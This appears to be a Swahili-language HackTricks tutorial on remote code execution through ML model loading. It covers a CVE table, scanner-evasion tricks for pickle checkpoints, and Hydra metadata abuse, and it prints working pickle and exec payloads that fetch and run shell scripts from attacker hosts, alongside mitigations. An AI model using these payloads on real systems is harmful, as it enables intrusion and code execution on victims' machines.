# <span class="translation-source-anchor" id="models-rce"></span>Miundo ya RCE

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="loading-models-to-rce"></span>Kupakia miundo kwenye RCE

Miundo ya Kujifunza kwa Mashine hushirikiwa kwa kawaida katika fomati tofauti, kama vile ONNX, TensorFlow, PyTorch, n.k. Miundo hii inaweza kupakiwa kwenye mashine za wasanidi programu au mifumo ya uzalishaji ili itumike. Kwa kawaida miundo haipaswi kuwa na msimbo hasidi, lakini kuna baadhi ya hali ambapo modeli inaweza kutumiwa kutekeleza msimbo wowote kwenye mfumo kama kipengele kilichokusudiwa au kwa sababu ya udhaifu katika maktaba ya kupakia modeli.

Jedwali lifuatalo linaorodhesha udhaifu wakilishi katika kategoria hii:

| **Mfumo / Zana**        | **Udhaifu (CVE ikiwa ipo)**                                                    | **Njia ya RCE**                                                                                                                           | **Marejeleo**                               |
|-----------------------------|------------------------------------------------------------------------------------------------------------------------------|------------------------------------------------------------------------------------------------------------------------------------------|----------------------------------------------|
| **PyTorch** (Python)        | *Uwekaji deserialization usio salama katika* `torch.load` **(CVE-2025-32434)**                                                              | Pickle hasidi ndani ya hifadhi ya modeli husababisha utekelezaji wa msimbo (kwa kukwepa kinga ya `weights_only`)                                        | |
| PyTorch **TorchServe**      | *ShellTorch* – **CVE-2023-43654**, **CVE-2022-1471**                                                                         | SSRF + upakuaji wa modeli hasidi husababisha utekelezaji wa msimbo; RCE ya Java deserialization katika API ya usimamizi                                        | |
| **NVIDIA Merlin Transformers4Rec** | Uwekaji deserialization usio salama wa hifadhi kupitia `torch.load` **(CVE-2025-23298)**                                           | Hifadhi isiyoaminika husababisha kichakataji cha pickle kuendeshwa wakati wa `load_model_trainer_states_from_checkpoint` → utekelezaji wa msimbo katika worker wa ML            | [ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)<sup>[[6]](#references)</sup> |
| **LangGraph** (hifadhi za checkpoint za SQLite/Redis) | SQLi + hook isiyo salama ya kiendelezi cha MessagePack **(CVE-2025-67644, CVE-2026-28277, CVE-2026-27022)** | Ufunguo wa `filter` unaodhibitiwa na mtumiaji huingiza sintaksia ya SQL/njia ya JSON, `UNION SELECT` hutengeneza safu ghushi ya checkpoint, kisha deserialization ya `msgpack` huingiza na kuita msimbo wa Python uliochaguliwa na mshambulizi | [Check Point 2026](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/) |
| **TensorFlow/Keras**        | **CVE-2021-37678** (YAML isiyo salama) <br> **CVE-2024-3660** (Keras Lambda)                                                      | Kupakia modeli kutoka YAML hutumia `yaml.unsafe_load` (utekelezaji wa msimbo) <br> Kupakia modeli yenye safu ya **Lambda** huendesha msimbo wowote wa Python          | |
| TensorFlow (TFLite)         | **CVE-2022-23559** (uchanganuzi wa TFLite)                                                                                          | Modeli ya `.tflite` iliyoundwa mahsusi husababisha kufurika kwa nambari kamili → uharibifu wa heap (uwezekano wa RCE)                                                      | |
| **Scikit-learn** (lugha ya Python)   | **CVE-2020-13092** (joblib/pickle)                                                                                           | Kupakia modeli kupitia `joblib.load` huendesha pickle yenye data ya `__reduce__` ya mshambulizi                                                   | |
| **NumPy** (Python)          | **CVE-2019-6446** (`np.load` isiyo salama) *inabishaniwa*                                                                              | Chaguo-msingi la `numpy.load` liliruhusu safu za vitu vilivyohifadhiwa kwa pickle – faili hasidi za `.npy/.npz` husababisha utekelezaji wa msimbo                                            | |
| **ONNX / Mazingira ya uendeshaji ya ONNX**     | **CVE-2022-25882** (upitishaji wa njia ya saraka) <br> **CVE-2024-5187** (upitishaji wa njia ya tar)                                                    | Njia ya uzani wa nje ya modeli ya ONNX inaweza kutoka nje ya saraka (kusoma faili zozote) <br> Tar ya modeli hasidi ya ONNX inaweza kubatilisha faili zozote (na kusababisha RCE) | |
| ONNX Runtime (hatari ya usanifu)  | *(Hakuna CVE)* Ops maalum za ONNX / mtiririko wa udhibiti                                                                                    | Modeli yenye opereta maalum huhitaji kupakia msimbo asilia wa mshambulizi; grafu changamano za modeli hutumia vibaya mantiki ili kutekeleza hesabu zisizokusudiwa   | |
| **Seva ya NVIDIA Triton**    | **CVE-2023-31036** (upitishaji wa njia)                                                                                          | Kutumia API ya kupakia modeli huku `--model-control` ikiwa imewezeshwa huruhusu upitishaji wa njia ya jamaa ili kuandika faili (kwa mfano, kubatilisha `.bashrc` kwa ajili ya RCE)    | |
| **GGML (umbizo la GGUF)**      | **CVE-2024-25664 … 25668** (kufurika mara nyingi kwa heap)                                                                         | Faili ya modeli ya GGUF iliyoharibika husababisha kufurika kwa bafa ya heap katika kichanganuzi, na kuwezesha utekelezaji wa msimbo wowote kwenye mfumo wa mwathiriwa                     | |
| **Keras (miundo ya zamani)**   | *(Hakuna CVE mpya)* Muundo wa zamani wa Keras H5                                                                                         | Muundo hasidi wa HDF5 (`.h5`) wenye msimbo wa safu ya Lambda bado hutekelezwa unapopakia (safe_mode ya Keras hailindi miundo ya zamani – “shambulio la kushusha toleo”) | |
| **Nyinginezo** (kwa ujumla)        | *Kasoro ya usanifu* – Usimbaji wa mfululizo wa Pickle                                                                                         | Zana nyingi za ML (kwa mfano, miundo ya modeli inayotumia pickle, Python `pickle.load`) hutekeleza msimbo wowote uliopachikwa kwenye faili za modeli isipokuwa hatua za kupunguza hatari zichukuliwe | |
| **NeMo / uni2TS / FlexTok (Hydra)** | Metadata isiyoaminika inayopitishwa kwa `hydra.utils.instantiate()` **(CVE-2025-23304, CVE-2026-22584, FlexTok)** | Metadata/usanidi wa modeli unaodhibitiwa na mshambulizi huweka `_target_` kuwa callable yoyote (kwa mfano, `builtins.exec`) → hutekelezwa wakati wa kupakia, hata kwa miundo “salama” (`.safetensors`, `.nemo`, `config.json` ya hazina) | [Unit42 2026](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/) |

Zaidi ya hayo, kuna baadhi ya modeli zinazotumia Python pickle, kama zile zinazotumiwa na [PyTorch](https://github.com/pytorch/pytorch/security), ambazo zinaweza kutumiwa kutekeleza msimbo wowote kwenye mfumo ikiwa hazitapakiwa kwa `weights_only=True`. Kwa hiyo, modeli yoyote inayotumia pickle inaweza kuwa hatarini zaidi kwa aina hii ya mashambulizi, hata kama haijaorodheshwa kwenye jedwali lililo hapo juu.

### <span class="translation-source-anchor" id="evading-static-checks-on-pickle-based-checkpoints"></span>Kukwepa ukaguzi tuli wa checkpoint zinazotumia pickle

Njia ya kupakia modeli inayotumia `pickle.load()`, `joblib.load()`, au `torch.load(..., weights_only=False)` bila vizuizi ni sehemu ya utekelezaji wa msimbo, si kichanganuzi tu.<sup>[[22]](#references)</sup> Katika PyTorch 2.6, `torch.load()` hutumia `weights_only=True` kama chaguomsingi wakati moduli maalum ya pickle haijatolewa; mifano iliyo hapa chini inahitaji kipakiaji kisicho na vizuizi au programu inayozima ulinzi huu ili kupakia kitu kisichotumika.<sup>[[4]](#references)</sup> Matokeo safi ya uchanganuzi tuli hayabadili mpaka huo.<sup>[[21]](#references)</sup>

Tazama [Uondoshaji wa mfululizo wa Python pickle](../pentesting-web/deserialization/#pickle) kwa primitive ya msingi ya `__reduce__` na [orodha ya Fickling ya ruhusa za uingizaji za ML](keras-model-deserialization-rce-and-gadget-hunting.md#ml-pickle-import-allowlisting-for-aiml-models-fickling) kwa ukaguzi wa uingizaji wakati wa utekelezaji.

#### <span class="translation-source-anchor" id="register-a-callable-then-resolve-it-with-ext2"></span>Sajili callable, kisha itafute kwa `EXT2`

Pickle inaweza kuita `copyreg.add_extension` kupitia `REDUCE`, na kusajili jozi ya moduli/jina chini ya msimbo wa kiendelezi wa nambari uliochaguliwa na mshambulizi. Baadaye, `EXT2` hutatua msimbo huo na kupata callable, ambayo `REDUCE` nyingine inaweza kuiita. Kwa hiyo, callable muhimu si kigezo cha opcode ya `GLOBAL` au `STACK_GLOBAL`. Binarly ilionyesha hili kwa kutumia `multiprocessing.util.spawnv_passfds`; vichanganuzi vinne kati ya vitano vilivyotathminiwa havikuligundua, ilhali SaferPickle ililigundua. Mabadiliko ya sajili na utatuzi wa `EXT2` hutokea ndani ya operesheni ileile ya kuondoa mfululizo.<sup>[[21]](#references)[[22]](#references)</sup>

```text
GLOBAL       'copyreg add_extension'
BINUNICODE   'multiprocessing.util'
BINUNICODE   'spawnv_passfds'
BININT2      31337
TUPLE3
REDUCE       # register the extension
POP
EXT2         31337  # resolve the callable
# Push its arguments, then REDUCE to call it
```

Huu ni mchoro wa opcode, si checkpoint kamili: kipakiaji cha nje lazima kikubali mtiririko wa pickle unaouzunguka. Kichanganuzi kinachotafuta tu vitu vya `GLOBAL` vinavyoitwa kwa njia hatari hukosa utafutaji unaofuata; kichanganuzi kisicho na usaidizi wa `EXT2` kinaweza kushindwa kabla ya kutoa uamuzi. Orodha kali ya vitu vinavyoruhusiwa bado inaweza kukataa `copyreg.add_extension` yenyewe.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="hide-constructed-code-object-types-behind-ordinary-functions"></span>Ficha aina za code object zilizoundwa ndani ya vitendaji vya kawaida

Msururu mwingine wa pickle unaweza kupata `FunctionType` kutoka kwa `type(copy.copy)` na `CodeType` kutoka kwa `type(copy.copy.__code__)`, kisha kuunda code object kutoka kwa bytecode iliyotolewa, kuifunga kama function, na kuiita. Toleo lililochapishwa hupata `__code__` kupitia `operator.methodcaller('__getattribute__', '__code__')`, kwa hiyo pickle haihitaji kuleta constructor yoyote kati ya hizo kwa jina. Muundo wa sehemu za `CodeType(...)` na bytecode yake hutegemea toleo la CPython; payload iliyoundwa kwa interpreter tofauti inaweza kushindwa kabla ya utekelezaji. SaferPickle bado iliashiria sampuli iliyoonyeshwa, lakini ikashusha daraja lake kuwa `suspicious`; vichanganuzi vingine vinne vilivyotathminiwa havikuigundua.<sup>[[21]](#references)[[22]](#references)</sup>

```python
from copy import copy
from operator import methodcaller
function_type = type(copy)
code_type = type(methodcaller('__getattribute__', '__code__')(copy))
# REDUCE can construct code_type(...) and function_type(code, {})
```

#### <span class="translation-source-anchor" id="trigger-a-second-model-load-from-a-pickle-argument"></span>Anzisha upakiaji wa pili wa modeli kutoka kwa hoja ya pickle

Pickle ya nje inaweza kuita `torch.storage._load_from_bytes` na kuipa kama hoja modeli iliyoserialishwa na mshambuliaji. Kazi hiyo huita `torch.load(io.BytesIO(b), weights_only=False)`, kwa hiyo modeli iliyopachikwa huondolewa mfululizo bila kizuizi cha weights-only, ingawa kwa kichanganuzi cha opcode cha kiwango cha juu inaonekana kama byte zinazopitishwa kwa callable moja. Upakiaji wa nje bado lazima uruhusu callable hiyo; `weights_only=True` haifanyi pickle ya nje ikubalike moja kwa moja. Vichanganuzi visivyochunguza upya byte zilizopachikwa vinaweza kukosa msururu wa ndani wa `GLOBAL`/`REDUCE`.<sup>[[21]](#references)[[23]](#references)</sup>

#### <span class="translation-source-anchor" id="resolve-a-legacy-pickle-module-name-at-load-time"></span>Tatua jina la moduli ya pickle ya zamani wakati wa upakiaji

Kwa itifaki za pickle zilizo chini ya 3, chaguo-msingi la Python la `fix_imports=True` hubadilisha rejeleo la `GLOBAL` la `commands.run` kuwa `subprocess.run` kupitia `_compat_pickle.IMPORT_MAPPING`. Kwa hiyo kichanganuzi kinacholinganisha mfuatano halisi wa moduli na orodha ya `subprocess` ya vitu vilivyopigwa marufuku kinaweza kukosa callable inayotumika wakati wa utekelezaji. Hili linahitaji kipakiaji kinachohifadhi ramani ya ulinganifu na kukubali hoja za mwito zinazotokana nayo.<sup>[[21]](#references)[[24]](#references)[[25]](#references)</sup>

#### <span class="translation-source-anchor" id="route-a-non-zip-checkpoint-past-a-zip-only-scanner"></span>Elekeza checkpoint isiyo ya ZIP ipite kichanganuzi kinachokubali ZIP pekee

Uteuzi wa umbizo unaweza kushindwa bila kutegemea ukaguzi wa opcode: Binarly iligundua kuwa ModelScan 0.8.8 ilielekeza faili za `.bin`, `.pt`, `.pth`, na `.ckpt` kwa kichanganuzi cha PyTorch maalumu kwa ZIP, na kuruka mkondo wa pickle usio wa ZIP badala ya kutumia kichanganuzi chake cha kawaida cha pickle. Pia iliandika muundo wa zamani wa modeli wa TAR ambao `torch.load()` hukubali, lakini ambao ModelScan na JFrog hawakukagua. Haya ni mapungufu mahususi kwa matoleo ya vichanganuzi, si sifa za kila kichanganuzi cha modeli.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="execute-before-a-static-parser-reaches-a-malformed-tail"></span>Tekeleza kabla kichanganuzi tuli hakijafikia sehemu ya mwisho yenye hitilafu

Kichanganuzi kinachopitia pickle kikamilifu kwa kutumia `pickletools.genops()` kinaweza kutoa hitilafu kinapokutana na opcode iliyokatika baada ya `REDUCE` halali. Unpickler isiyo na vizuizi huwa tayari imeita callable kabla haijakutana na sehemu hiyo ya mwisho, hata kama upakiaji mzima baadaye utatoa hitilafu. Sampuli iliyoripotiwa iliweka `BINUNICODE` iliyokatika mara tu baada ya `REDUCE` iliyotekeleza mwito, na kusababisha `pickletools.genops()` kushindwa huku athari ya awali ya kuandika faili ikiwa tayari imetokea. Hii hukwepa kichanganuzi ikiwa tu kitachukulia hitilafu ya uchanganuzi kuwa haina tatizo au kuruka faili. Ni muhimu tu pale athari ya kando inapokuwa na maana bila modeli kurejeshwa kwa mafanikio; lengwa linalohitaji upakiaji ukamilike linaweza kukataa kifaa hicho.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="hydra-metadata--rce-works-even-with-safetensors"></span>Metadata ya Hydra → RCE (hufanya kazi hata kwa safetensors)

`hydra.utils.instantiate()` huleta na kuita `_target_` yoyote yenye nukta katika kitu cha usanidi/metadata. Maktaba kama Hugging Face Transformers zinapoingiza **metadata ya modeli isiyoaminika** kwenye `instantiate()`, mshambulizi anaweza kutoa kitu kinachoweza kuitwa na hoja ambazo hutekelezwa mara moja wakati wa kupakia modeli (hakuna pickle inayohitajika).<sup>[[11]](#references)</sup><sup>[[12]](#references)</sup><sup>[[13]](#references)</sup>

Mfano wa mzigo wa shambulizi (hufanya kazi katika `.nemo` `model_config.yaml`, `config.json` ya repo, au `__metadata__` ndani ya `.safetensors`):

```yaml
_target_: builtins.exec
_args_:
  - "import os; os.system('curl http://ATTACKER/x|bash')"
```

Mambo muhimu:
- Huwashwa kabla ya uanzishaji wa modeli katika NeMo `restore_from/from_pretrained`, coders za Hugging Face za uni2TS, na vipakiaji vya FlexTok.
- Orodha ya Hydra ya kuzuia nyuzi inaweza kukwepwa kwa kutumia njia mbadala za uingizaji (kwa mfano, `enum.bltns.eval`) au majina yanayotatuliwa na programu (kwa mfano, `nemo.core.classes.common.os.system` → `posix`).<sup>[[14]](#references)</sup>
- FlexTok pia huchanganua metadata iliyogeuzwa kuwa mfuatano kwa kutumia `ast.literal_eval`, na hivyo kuwezesha DoS (matumizi kupita kiasi ya CPU/kumbukumbu) kabla ya mwito wa Hydra.

### <span class="translation-source-anchor" id="--invokeai-rce-via-torchload-cve-2024-12029"></span>🆕 RCE ya InvokeAI kupitia `torch.load` (CVE-2024-12029)

`InvokeAI` ni kiolesura maarufu cha wavuti cha programu huria kwa Stable-Diffusion. Matoleo **5.3.1 – 5.4.2** yanaweka wazi sehemu ya mwisho ya REST `/api/v2/models/install` inayowaruhusu watumiaji kupakua na kupakia modeli kutoka URL zozote.<sup>[[1]](#references)</sup>

Kwa ndani, sehemu hiyo ya mwisho hatimaye huita:

```python
checkpoint = torch.load(path, map_location=torch.device("meta"))
```

Faili iliyotolewa inapokuwa **checkpoint ya PyTorch (`*.ckpt`)**, `torch.load` hufanya **uondoshaji wa mfululizo wa pickle**.  Kwa kuwa maudhui hutoka moja kwa moja kwenye URL inayodhibitiwa na mtumiaji, mshambulizi anaweza kupachika kitu hasidi chenye mbinu maalum ya `__reduce__` ndani ya checkpoint; mbinu hiyo hutekelezwa **wakati wa uondoshaji wa mfululizo**, na kusababisha **utekelezaji wa msimbo wa mbali (RCE)** kwenye seva ya InvokeAI.

Athari hii ya kiusalama ilipewa nambari **CVE-2024-12029** (CVSS 9.8, EPSS 61.17 %).

#### <span class="translation-source-anchor" id="exploitation-walk-through"></span>Mwongozo wa hatua kwa hatua wa unyonyaji

1. Unda checkpoint hasidi:

```python
# payload_gen.py
import pickle, torch, os

class Payload:
    def __reduce__(self):
        return (os.system, ("/bin/bash -c 'curl http://ATTACKER/pwn.sh|bash'",))

with open("payload.ckpt", "wb") as f:
    pickle.dump(Payload(), f)
```

2. Pangisha `payload.ckpt` kwenye seva ya HTTP unayoidhibiti (kwa mfano, `http://ATTACKER/payload.ckpt`).
3. Washa sehemu ya mwisho iliyo hatarini (uthibitishaji hauhitajiki):

```python
import requests

requests.post(
    "http://TARGET:9090/api/v2/models/install",
    params={
        "source": "http://ATTACKER/payload.ckpt",  # remote model URL
        "inplace": "true",                         # write inside models dir
        # the dangerous default is scan=false → no AV scan
    },
    json={},                                         # body can be empty
    timeout=5,
)
```

4. InvokeAI inapopakua faili, huita `torch.load()` → kifaa cha `os.system` hutekelezwa na mshambulizi hupata uwezo wa kutekeleza msimbo katika muktadha wa mchakato wa InvokeAI.

Unyonyaji ulioandaliwa tayari: moduli ya **Metasploit** `exploit/linux/http/invokeai_rce_cve_2024_12029` huendesha mtiririko wote kiotomatiki.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="conditions"></span>Masharti

•  InvokeAI 5.3.1-5.4.2 (bendera ya uchanganuzi chaguomsingi **false**)
•  `/api/v2/models/install` inaweza kufikiwa na mshambuliaji
•  Mchakato una ruhusa za kutekeleza amri za shell

#### <span class="translation-source-anchor" id="mitigations"></span>Hatua za Kupunguza Hatari

* Sasisha hadi **InvokeAI ≥ 5.4.3** – kiraka huweka `scan=True` kama chaguomsingi na huchanganua programu hasidi kabla ya kuondoa mfululizo wa data.<sup>[[2]](#references)</sup>
* Kwa kamusi za hali ya tenzori, tumia API iliyoandikwa kwenye nyaraka `torch.load(file, weights_only=True)`.<sup>[[26]](#references)</sup> Hii huzuia aina fulani za uondoaji wa pickle lakini haizuii kunyimwa huduma.<sup>[[4]](#references)</sup>
* Tekeleza orodha zinazoruhusiwa / sahihi za vyanzo vya modeli na endesha huduma kwa kutumia kiwango cha chini kabisa cha ruhusa.

> ⚠️ Kumbuka kwamba **umbizo lolote** linalotegemea pickle ya Python (ikiwemo faili nyingi za `.pt`, `.pkl`, `.ckpt`, `.pth`) si salama kabisa kuondoa mfululizo wa data kutoka vyanzo visivyoaminika.

---

Kwa matoleo ya zamani ya InvokeAI yaliyo nyuma ya proksi ya kinyume, ongeza sheria hizi kwenye eneo la proksi la usakinishaji wa modeli lililopo. Nginx husimama kwenye sheria ya kwanza inayolingana, kwa hivyo orodha ya kuruhusu ya CI lazima iwe kabla ya `deny all`; kuzipanga kinyume pia huzuia wateja wa CI.<sup>[[27]](#references)</sup>

```nginx
location /api/v2/models/install {
    allow 10.0.0.0/8;               # only internal CI network can call it
    deny all;                       # block all other client addresses
}
```

### <span class="translation-source-anchor" id="-nvidia-merlin-transformers4rec-rce-via-unsafe-torchload-cve-2025-23298"></span>🆕 RCE katika NVIDIA Merlin Transformers4Rec kupitia `torch.load` isiyo salama (CVE-2025-23298)

Transformers4Rec ya NVIDIA (sehemu ya Merlin) ilikuwa na kipakiaji cha vituo vya ukaguzi kisicho salama ambacho kiliita moja kwa moja `torch.load()` kwenye njia zilizotolewa na mtumiaji. Kwa kuwa `torch.load` hutegemea `pickle` ya Python, kituo cha ukaguzi kinachodhibitiwa na mshambuliaji kinaweza kutekeleza msimbo wowote kupitia reducer wakati wa kuondoa mfululizo wa data.<sup>[[5]](#references)</sup>

Njia iliyo hatarini (kabla ya marekebisho): `transformers4rec/torch/trainer/trainer.py` → `load_model_trainer_states_from_checkpoint(...)` → `torch.load(...)`.

Kwa nini hii husababisha RCE: Katika pickle ya Python, kitu kinaweza kufafanua reducer (`__reduce__`/`__setstate__`) inayorejesha callable na hoja. Callable hutekelezwa wakati wa kuondoa pickle. Ikiwa kitu kama hicho kipo kwenye kituo cha ukaguzi, hutekelezwa kabla ya uzani wowote kutumiwa.

Mfano mdogo wa kituo cha ukaguzi hasidi:

```python
import torch

class Evil:
    def __reduce__(self):
        import os
        return (os.system, ("id > /tmp/pwned",))

# Place the object under a key guaranteed to be deserialized early
ckpt = {
    "model_state_dict": Evil(),
    "trainer_state": {"epoch": 10},
}

torch.save(ckpt, "malicious.ckpt")
```

Njia za usambazaji na wigo wa madhara:
- Vituo vya ukaguzi/modeli vilivyowekewa trojani na kushirikiwa kupitia hazina, hifadhi za bucket au rejista za vizalia
- Mabomba ya kiotomatiki ya kuendelea/kusambaza yanayopakia vituo vya ukaguzi kiotomatiki
- Utekelezaji hufanyika ndani ya wafanyakazi wa mafunzo/ufanyaji hitimisho, mara nyingi wakiwa na ruhusa za juu (kwa mfano, root ndani ya kontena)

Marekebisho: Commit [b7eaea5](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903) (PR #802) ilibadilisha `torch.load()` ya moja kwa moja na kiondoaji mfululizo wa data chenye vizuizi na orodha ya vinavyoruhusiwa, kilichotekelezwa katika `transformers4rec/utils/serialization.py`. Kipakiaji kipya huthibitisha aina/sehemu na huzuia callable za kiholela kuitwa wakati wa kupakia.<sup>[[7]](#references)</sup>

Mwongozo wa kujilinda mahususi kwa vituo vya ukaguzi vya PyTorch:
- Usiondoe pickle ya data isiyoaminika. Ikiwezekana, pendelea umbizo lisilotekeleza msimbo kama [Safetensors](https://huggingface.co/docs/safetensors/index) au ONNX.
- Ikiwa ni lazima utumie usimbaji mfululizo wa PyTorch, hakikisha `weights_only=True` (inayotumika katika matoleo mapya ya PyTorch) au tumia kiondoaji pickle maalum chenye orodha ya vinavyoruhusiwa, sawa na kiraka cha Transformers4Rec.<sup>[[4]](#references)</sup>
- Thibitisha asili/sahihi za modeli na tenga uondoaji wa mfululizo wa data (seccomp/AppArmor; mtumiaji asiye root; mfumo wa faili wenye vizuizi na bila muunganisho wa mtandao unaotoka).
- Fuatilia michakato tanzu isiyotarajiwa kutoka kwa huduma za ML wakati wa kupakia vituo vya ukaguzi; fuatilia matumizi ya `torch.load()`/`pickle`.

Marejeleo ya POC na yaliyo hatarini/viraka:<sup>[[8]](#references)</sup><sup>[[9]](#references)</sup><sup>[[10]](#references)</sup>
- Kipakiaji hatarishi kabla ya kiraka: https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js<sup>[[8]](#references)</sup>
- POC ya checkpoint hasidi: https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js<sup>[[9]](#references)</sup>
- Kipakiaji baada ya kiraka: https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="example--crafting-a-malicious-pytorch-model"></span>Mfano – kuunda modeli hasidi ya PyTorch

- Unda modeli:

```python
# attacker_payload.py
import torch
import os

class MaliciousPayload:
    def __reduce__(self):
        # This code will be executed when unpickled (e.g., on model.load_state_dict)
        return (os.system, ("echo 'You have been hacked!' > /tmp/pwned.txt",))

# Create a fake model state dict with malicious content
malicious_state = {"fc.weight": MaliciousPayload()}

# Save the malicious state dict
torch.save(malicious_state, "malicious_state.pth")
```

- Pakia modeli:

```python
# victim_load.py
import torch
import torch.nn as nn

class MyModel(nn.Module):
    def __init__(self):
        super().__init__()
        self.fc = nn.Linear(10, 1)

model = MyModel()

# ⚠️ This will trigger code execution from pickle inside the .pth file
model.load_state_dict(torch.load("malicious_state.pth", weights_only=False))

# /tmp/pwned.txt is created even if you get an error
```

### <span class="translation-source-anchor" id="deserialization-tencent-facedetection-dsfd-resnet-cve-2025-13715--zdi-25-1183"></span>Uondoaji wa mfululizo wa Tencent FaceDetection-DSFD resnet (CVE-2025-13715 / ZDI-25-1183)

FaceDetection-DSFD ya Tencent hutoa endpoint ya `resnet` inayoondoa mfululizo wa data inayodhibitiwa na mtumiaji. ZDI ilithibitisha kuwa mshambulizi wa mbali anaweza kumshawishi mwathiriwa kupakia ukurasa/faili hasidi, kuisababisha itume blob iliyosanifiwa kwa makusudi kwenye endpoint hiyo, na kuchochea uondoaji wa mfululizo kama `root`, na hivyo kusababisha udhibiti kamili wa mfumo.

Mtiririko wa unyonyaji huu unafanana na matumizi mabaya ya kawaida ya pickle:

```python
import pickle, os, requests

class Payload:
    def __reduce__(self):
        return (os.system, ("curl https://attacker/p.sh | sh",))

blob = pickle.dumps(Payload())
requests.post("https://target/api/resnet", data=blob,
              headers={"Content-Type": "application/octet-stream"})
```

Gadget yoyote inayoweza kufikiwa wakati wa uondoaji wa mfululizo (viundaji, `__setstate__`, callbacks za mifumo, n.k.) inaweza kutumiwa kwa madhara kwa njia hiyo hiyo, bila kujali kama usafirishaji ulifanywa kupitia HTTP, WebSocket, au faili iliyowekwa kwenye saraka inayofuatiliwa.



### <span class="translation-source-anchor" id="langgraph-checkpointer-sqli--messagepack-rce"></span>SQLi katika checkpointer ya LangGraph → RCE kupitia MessagePack

Mnyororo huu wa mashambulizi unavutia kwa sababu mshambuliaji **hahitajiki kupakia faili hasidi ya modeli**. Badala yake, programu hufichua **API ya kudumu ya wakala wa AI** (`get_state_history(..., filter=...)`) na ingizo la mtumiaji hufika kwenye kiunda hoja za checkpointer.

#### <span class="translation-source-anchor" id="1-structural-sqli-in-metadata-filters"></span>1. SQLi ya kimuundo katika vichujio vya metadata

Muundo hatarishi wa SQLite ulionekana hivi:

```python
for query_key, query_value in filter.items():
    operator, param_value = _where_value(query_value)
    predicates.append(
        f"json_extract(CAST(metadata AS TEXT), '$.{query_key}') {operator}"
    )
```

Thamani huunganishwa baadaye, lakini `query_key` huunganishwa kwenye **mfuatano wa njia ya JSON**, kwa hiyo `'` ndani ya ufunguo wa kamusi hutoka kwenye `'$.{query_key}'` na kuingiza SQL. Somo hili linatumika pia kwa **njia za JSON, vitambulishi, waendeshaji, `LIMIT`, na sehemu za TTL**: vishikilia nafasi hulinda thamani pekee, si sintaksia ya kimuundo ya hoja.

#### <span class="translation-source-anchor" id="2-union-select-can-target-downstream-sinks-not-just-data-theft"></span>2. `UNION SELECT` inaweza kulenga sehemu zinazotumia matokeo baadaye, si kuiba data pekee

Hoja hurejesha `type` na baiti za `checkpoint` zilizowekwa katika mfululizo, ambazo baadaye hutumiwa kama:

```python
self.serde.loads_typed((type, checkpoint))
```

Hii inamaanisha kuwa SQLi katika kifungu cha `WHERE` inaweza kuingiza **safu ya matokeo bandia**:

```sql
UNION SELECT 'thread1', 'ns', 'checkpoint1', NULL, 'msgpack', X'<payload>', '{}'
```

Ikiwa msimbo wa baadaye utachanganua, kuondoa mfululizo, kuandika, au kutekeleza safu yoyote iliyochaguliwa, tambua safu hizo zinapelekwa kwa sehemu gani za matumizi. Katika hali hii, safu bandia hubadilisha SQLi kuwa **uondoaji wa mfululizo unaodhibitiwa na mshambulizi**.

#### <span class="translation-source-anchor" id="3-unsafe-messagepack-extension-hooks-are-equivalent-to-code-gadgets"></span>3. Vihooki visivyo salama vya viendelezi vya MessagePack ni sawa na gadget za msimbo

Njia ya `msgpack` ya LangGraph ilitumia kihooki maalum cha kiendelezi kilichofungua tuple iliyopachikwa na kutekeleza:

```python
getattr(importlib.import_module(tup[0]), tup[1])(tup[2])
```

Kwa hiyo, kitu cha kiendelezi cha MessagePack kinachosimba kitu sawa na `("os", "system", "id > /tmp/pwned")` huingiza `os`, kutatua `system`, na kutekeleza amri. Unapokagua mifumo ya AI, chunguza **visimbuaji maalum vya MessagePack/JSON/pickle** ili kubaini uingizaji wa moduli unaobadilika, reflection, au ugawaji wa kazi kwa callable yoyote.

#### <span class="translation-source-anchor" id="4-practical-audit-pattern-for-agent-frameworks"></span>4. Muundo wa ukaguzi wa vitendo kwa mifumo ya mawakala

Kagua ingizo lolote linalodhibitiwa na mtumiaji linalofikia:
- API za kuorodhesha historia ya hali / kumbukumbu / uchezaji upya / vituo vya ukaguzi
- vijenzi vya vichujio vilivyopangwa vinavyozalisha SQL au vipande vya hoja za Redis
- visimbuaji maalum (`pickle`, `msgpack`, vihooki vya vitu vya `json`, wajenzi wa YAML)
- njia za urejeshaji zinazoamini safu mlalo zilizorejeshwa na tabaka la uhifadhi

Mnyororo huu mahususi uliathiri uwekaji wa LangGraph unaojisimamia wenyewe unaotumia **SQLite** au vikaguzi vya hali vya **Redis** wakati watumiaji wasioaminika wangeweza kudhibiti `filter`. Matoleo yaliyorekebishwa yaliyoainishwa kwenye ufichuzi yalikuwa `langgraph-checkpoint-sqlite 3.0.1+`, `langgraph 1.0.10+`, `langgraph-checkpoint-redis 1.0.2+`, na `langgraph-checkpoint 4.0.1+`.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="mlflow-pyfunc-artifact-overwrite-to-pickle-rce"></span>Kubadilisha kifaa cha MLflow PyFunc ili kusababisha RCE kupitia pickle

MLflow PyFunc iliyoundwa kutoka kwa `PythonModel` inaweza kuhifadhi kitu kilichosimbwa kama `python_model.pkl`. Metadata ya modeli hutaja `mlflow.pyfunc.model` kama kipakiaji chake, na utekelezaji wa MLflow hutumia jina hili la faili kwa modeli ya Python iliyohifadhiwa. Kwa hiyo, ruhusa ya kuandika kwenye hifadhi ya vifaa inaweza kusababisha utekelezaji wa msimbo katika programu nyingine ambayo baadaye hupakia modeli hiyo.<sup>[[17]](#references)[[18]](#references)</sup>

